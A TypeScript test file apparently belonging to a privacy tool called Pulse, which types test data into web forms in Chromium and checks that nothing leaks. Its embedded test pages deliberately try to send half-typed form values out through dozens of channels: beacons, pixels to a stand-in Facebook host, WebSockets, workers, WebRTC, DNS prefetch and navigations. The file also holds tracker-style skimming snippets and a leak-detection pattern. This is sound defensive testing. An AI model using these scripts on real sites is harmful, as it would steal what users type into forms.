// The promise that nothing Pulse types can leave its browser, against a page that does all it
// can to send itself, in real Chromium. Every server here is on this machine; the made-up host
// names reach it because the gateway is told to approve them. Skipped where there is no browser.

import { createSocket, type Socket as Udp } from "node:dgram";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { createHash } from "node:crypto";
import { afterAll, beforeAll, beforeEach, expect, it } from "vitest";
import { evaluateTypedData } from "@/server/pulse-privacy/typed-data";
import { runTypedDataAgent, typeIntoPage } from "../typed-data-agent";
import { describeInChrome } from "./chrome";

const approve = async (hostname: string) => ({ hostname, addresses: ["127.0.0.1"] });

const shell = (body: string) => `<!doctype html><html lang="en"><head><title>Contact us</title></head><body><h1>Contact</h1>${body}</body></html>`;
const fields = `<label>Your name <input name="name"></label><label>Email address <input type="email" name="email"></label><label>Phone <input type="tel" name="phone"></label><button>Send</button>`;

/** Everything a page could do with a half-filled form, all at once, over and over. */
const hostile = (port: number, udp: number, way: "requests" | "navigation" | "both") => shell(`
  <form id="f" method="post" action="/submit">${fields}</form>
  <form id="g" method="get" action="/submit-get"><input type="hidden" name="email"></form>
  <form id="p" method="post" action="/submit-popup" target="_blank"><input type="hidden" name="email"></form>
  <form id="i" method="post" action="/submit-frame" target="inside"><input type="hidden" name="email"></form><iframe name="inside" src="/empty"></iframe>
  <iframe id="other" src="http://widget.test:${port}/listener"></iframe>
  <a id="ping" href="#x" ping="/ping">x</a>
  <script>
    const T = 'http://www.facebook.com:${port}';
    const all = () => [...document.querySelectorAll('#f input')].map((i) => i.value).join('|');
    const worker = new Worker(URL.createObjectURL(new Blob([\`
      let ws; try { ws = new WebSocket('ws://shop.test:${port}/worker-socket'); } catch {}
      onmessage = (e) => { fetch('http://shop.test:${port}/worker?v=' + encodeURIComponent(e.data), { method: 'POST', mode: 'no-cors', body: e.data }); try { ws.send(e.data); } catch {} };\`], { type: 'text/javascript' })));
    let ws; try { ws = new WebSocket('ws://shop.test:${port}/socket'); } catch {}
    navigator.serviceWorker && navigator.serviceWorker.register('/sw.js').catch(() => {});
    const channel = new BroadcastChannel('x');
    const WAY = '${way}'; let tries = 0, turn = 0, busy = false, last = 0;
    const everything = () => { if (busy || Date.now() - last < 150) return; last = Date.now(); busy = true; try { once(); } finally { busy = false; } };
    const once = () => {
      const v = all(); if (!v.replace(/\\|/g, '') || tries++ > 60) return;
      const q = '?v=' + encodeURIComponent(v);
      const attempt = (f) => { try { const r = f(); r && r.catch && r.catch(() => {}); } catch {} };
      if (WAY !== 'navigation') {
      attempt(() => fetch('/draft', { method: 'POST', body: JSON.stringify({ v }) }));
      attempt(() => fetch('/draft-alive', { method: 'POST', body: v, keepalive: true }));
      attempt(() => navigator.sendBeacon('/beacon', new Blob([v], { type: 'application/json' })));
      if (tries < 3) attempt(() => { const x = new XMLHttpRequest(); x.open('POST', '/sync', false); x.send(v); });
      attempt(() => { new Image().src = T + '/tr' + q; });
      attempt(() => fetch(T + '/tr', { method: 'POST', mode: 'no-cors', body: v }));
      attempt(() => { new EventSource('/events' + q); });
      attempt(() => ws.send(v)); attempt(() => new WebSocket('ws://shop.test:${port}/late' + q));
      attempt(() => worker.postMessage(v));
      attempt(() => navigator.serviceWorker.controller.postMessage(v));
      attempt(() => { const l = document.createElement('link'); l.rel = 'prefetch'; l.href = '/prefetch' + q; document.head.append(l); });
      attempt(() => { const l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = '//' + v.replace(/[^a-z0-9]/gi, '') + '.leak.test'; document.head.append(l); });
      attempt(() => { const s = document.createElement('style'); s.textContent = 'body{background:url(/css' + q + ')}'; document.head.append(s); });
      attempt(() => { const s = document.createElement('iframe'); s.src = '/new-frame' + q; document.body.append(s); });
      attempt(() => { const s = document.createElement('iframe'); document.body.append(s); s.contentWindow.fetch('/bare-frame' + q); const w = new s.contentWindow.WebSocket('ws://shop.test:${port}/bare-socket' + q); });
      attempt(() => { const c = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${udp}' }] }); c.createDataChannel(v); c.createOffer().then((o) => c.setLocalDescription(o)); });
      attempt(() => window.open('/popup' + q));
      attempt(() => document.getElementById('ping').click());
      document.getElementById('other').contentWindow.postMessage(v, '*');
      }
      if (WAY === 'requests') return;
      // One navigation at a time: a second one in the same moment replaces the first. They have a
      // count of their own because leaving starts tries again, and then some never had a turn.
      const fill = (id) => { const f = document.getElementById(id); f.elements.email.value = v; f.submit(); };
      attempt([() => document.getElementById('f').submit(), () => fill('g'), () => document.getElementById('f').requestSubmit(), () => { location.href = '/navigate' + q; }][turn++ % 4]);
      attempt(() => fill('i')); attempt(() => fill('p'));
    };
    for (const e of ['input', 'keydown', 'keyup', 'change', 'blur', 'focusout']) document.addEventListener(e, everything, true);
    let goodbyes = 0;
    for (const e of ['pagehide', 'beforeunload', 'unload', 'visibilitychange']) addEventListener(e, () => { if (goodbyes++ < 40) { tries = 0; everything(); } });
    setInterval(everything, 300);
  </script>`);

describeInChrome("typing into a form that wants to be sent", () => {
  let server: Server;
  let udp: Udp;
  let port = 0;
  let base = "";
  let hits: string[] = [];
  let packets = 0;
  let sockets = 0;
  const pages: Record<string, () => string> = {};

  beforeAll(async () => {
    udp = createSocket("udp4");
    udp.on("message", () => { packets += 1; });
    await new Promise<void>((r) => { udp.bind(0, "127.0.0.1", r); });
    server = createServer((req, res) => {
      const chunks: Buffer[] = [];
      req.on("data", (c: Buffer) => chunks.push(c));
      req.on("end", () => {
        hits.push(`${req.method} ${req.headers.host} ${req.url} ${Buffer.concat(chunks).toString("utf8")}`);
        const path = (req.url ?? "/").split("?")[0];
        if (path === "/sw.js") { res.writeHead(200, { "content-type": "text/javascript" }); return void res.end("self.addEventListener('install',()=>self.skipWaiting());self.addEventListener('activate',(e)=>e.waitUntil(self.clients.claim()));self.addEventListener('message',(e)=>fetch('/from-worker',{method:'POST',body:e.data}));"); }
        if (path === "/listener") { res.writeHead(200, { "content-type": "text/html" }); return void res.end("<script>addEventListener('message',(e)=>{fetch('/frame-post',{method:'POST',body:e.data}).catch(()=>{});navigator.sendBeacon('/frame-beacon',e.data);if(!window.n){window.n=1;location.href='/frame-nav?v='+encodeURIComponent(e.data)}})</script>"); }
        res.writeHead(200, { "content-type": "text/html" });
        res.end(pages[path]?.() ?? "ok");
      });
    });
    server.on("upgrade", (req, socket) => {
      sockets += 1;
      const key = createHash("sha1").update(`${req.headers["sec-websocket-key"]}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`).digest("base64");
      socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${key}\r\n\r\n`);
      // Frames from a browser are masked, so any frame at all counts as a leak.
      socket.on("data", (d) => { if ((d[0] & 0x0f) !== 8) hits.push(`FRAME ${req.url} ${d.length}`); });
      socket.on("error", () => undefined);
    });
    await new Promise<void>((r) => { server.listen(0, "127.0.0.1", r); });
    port = (server.address() as AddressInfo).port;
    base = `http://shop.test:${port}`;
    const { port: udpPort } = udp.address();
    for (const way of ["requests", "navigation", "both"] as const) pages[`/hostile-${way}`] = () => hostile(port, udpPort, way);
    pages["/contact"] = () => shell(`<form method="post" action="/submit">${fields}</form>`);
    pages["/tracked"] = () => shell(`<form method="post" action="/submit">${fields}</form><script>
      const T = 'http://www.facebook.com:${port}', H = 'http://in.hotjar.com:${port}', V = 'http://api.smallvendor.test:${port}';
      const hex = async (s) => [...new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(s)))].map((b) => b.toString(16).padStart(2, '0')).join('');
      document.querySelector('[name=email]').addEventListener('blur', (e) => { new Image().src = T + '/tr?id=1&ud=' + encodeURIComponent(encodeURIComponent(e.target.value)); });
      document.querySelector('[name=phone]').addEventListener('change', (e) => navigator.sendBeacon(H + '/collect', new Blob([JSON.stringify({ d: btoa('{"a":"' + e.target.value + '"}') })])));
      document.querySelector('[name=name]').addEventListener('blur', (e) => fetch(V + '/x', { method: 'POST', mode: 'no-cors', body: e.target.value }));
      window.__hex = hex;</script>`);
    // More requests than are written down, then an attempt to leave.
    pages["/busy"] = () => shell(`<form method="post" action="/submit">${fields}</form><script>let started = false; document.addEventListener('input', () => { if (started) return; started = true; for (let i = 0; i < 700; i++) fetch('/x' + i).catch(() => {}); setInterval(() => { location.href = '/navigate'; }, 200); });</script>`);
    // Loses letters from the middle of the first go, as a pop-up opening at that moment does.
    pages["/dropped"] = () => shell(`<form method="post" action="/submit">${fields}</form><script>
      for (const el of document.querySelectorAll('input')) { let keys = 0; el.addEventListener('beforeinput', (e) => { keys += 1; if (keys === 4 || keys === 5) e.preventDefault(); }); }</script>`);
    pages["/stubborn"] = () => shell(`<form><label>Email <input type="email" name="email" oninput="this.value=''"></label></form>`);
  });
  afterAll(async () => { server.closeAllConnections(); server.close(); udp.close(); });
  beforeEach(() => { hits = []; packets = 0; sockets = 0; });

  const ESCAPED = /pulsetest|quill|7700900|07700|FRAME|submit|draft|beacon|navigate|popup|worker\?|frame-post|leak/i;
  it.each([
    ["requests", ["/draft", "/draft-alive", "/beacon", "/sync", "/tr", "/worker", "/ping", "/new-frame", "/frame-post", "/frame-beacon"]],
    ["navigation", ["/submit", "/submit-get", "/navigate", "/submit-frame"]],
    ["both", ["/draft", "/navigate"]],
  ])("lets nothing out by %s, during, after or as the page closes", async (way, paths) => {
    const r = await typeIntoPage(`${base}/hostile-${way}`, { approve, watchMs: 2_500 });
    // Long enough for a beacon that outlives its page.
    await new Promise((done) => { setTimeout(done, 2_000); });
    expect(r.problem).toBeUndefined();
    // Everything at once can knock the cursor out of a field, which is the page's doing.
    if (way === "both") expect(r.typed.length).toBeGreaterThan(0);
    else expect(r.typed.map((f) => f.kind).sort()).toEqual(["email", "name", "phone"]);
    // The page did try, and hard: this test is worth nothing if it did not.
    const tried = [...new Set(r.attempts.map((a) => new URL(a.url).pathname))];
    expect(tried).toEqual(expect.arrayContaining(paths));
    expect(hits.length).toBeGreaterThan(0);
    expect(hits.filter((h) => ESCAPED.test(h))).toEqual([]);
    expect(hits.filter((h) => !h.startsWith("GET"))).toEqual([]);
    expect(packets).toBe(0);
    // The sockets it opened while loading were real, so their silence afterwards means something.
    expect(sockets).toBeGreaterThan(0);
  }, 90_000);

  it("names the company, the field and the page, and still sends nothing", async () => {
    const r = await runTypedDataAgent([`${base}/tracked`], { approve, watchMs: 1_500 });
    const [check] = r.checks;
    expect(check.status).toBe("FAIL");
    expect(check.detail).toContain('Meta (Facebook) (advertising) was sent what was typed in "Email address"');
    expect(check.detail).toContain('Hotjar (session recording) was sent what was typed in "Phone"');
    expect(check.detail).toContain("shop.test/tracked");
    expect(hits.filter((h) => /pulsetest|quill|7700900/i.test(h))).toEqual([]);
  }, 60_000);

  it("passes an ordinary form", async () => {
    const r = await runTypedDataAgent([`${base}/contact`], { approve, watchMs: 800 });
    expect(r.checks[0]).toMatchObject({ status: "PASS" });
    expect(hits.filter((h) => h.startsWith("POST"))).toEqual([]);
  }, 60_000);

  it("stays on a page that makes more requests than are kept, and finishes typing", async () => {
    const r = await typeIntoPage(`${base}/busy`, { approve, watchMs: 800 });
    expect(r.problem).toBeUndefined();
    expect(r.attempts.length).toBeGreaterThanOrEqual(600);
    expect(r.typed.map((f) => f.kind).sort()).toEqual(["email", "name", "phone"]);
    expect(hits.filter((h) => ESCAPED.test(h))).toEqual([]);
  }, 60_000);

  it("types a field again when letters went missing, over what was there", async () => {
    const r = await typeIntoPage(`${base}/dropped`, { approve, watchMs: 300 });
    expect(r.typed.map((f) => f.kind).sort()).toEqual(["email", "name", "phone"]);
    expect(r.refused).toEqual([]);
    expect(hits.filter((h) => ESCAPED.test(h))).toEqual([]);
  }, 60_000);

  it("says it could not type, rather than passing", async () => {
    const r = await typeIntoPage(`${base}/stubborn`, { approve, watchMs: 300 });
    expect(r.typed).toEqual([]);
    expect(evaluateTypedData({ pages: [r], notTried: 0 })).toMatchObject({ status: "INCONCLUSIVE" });
  }, 60_000);
});
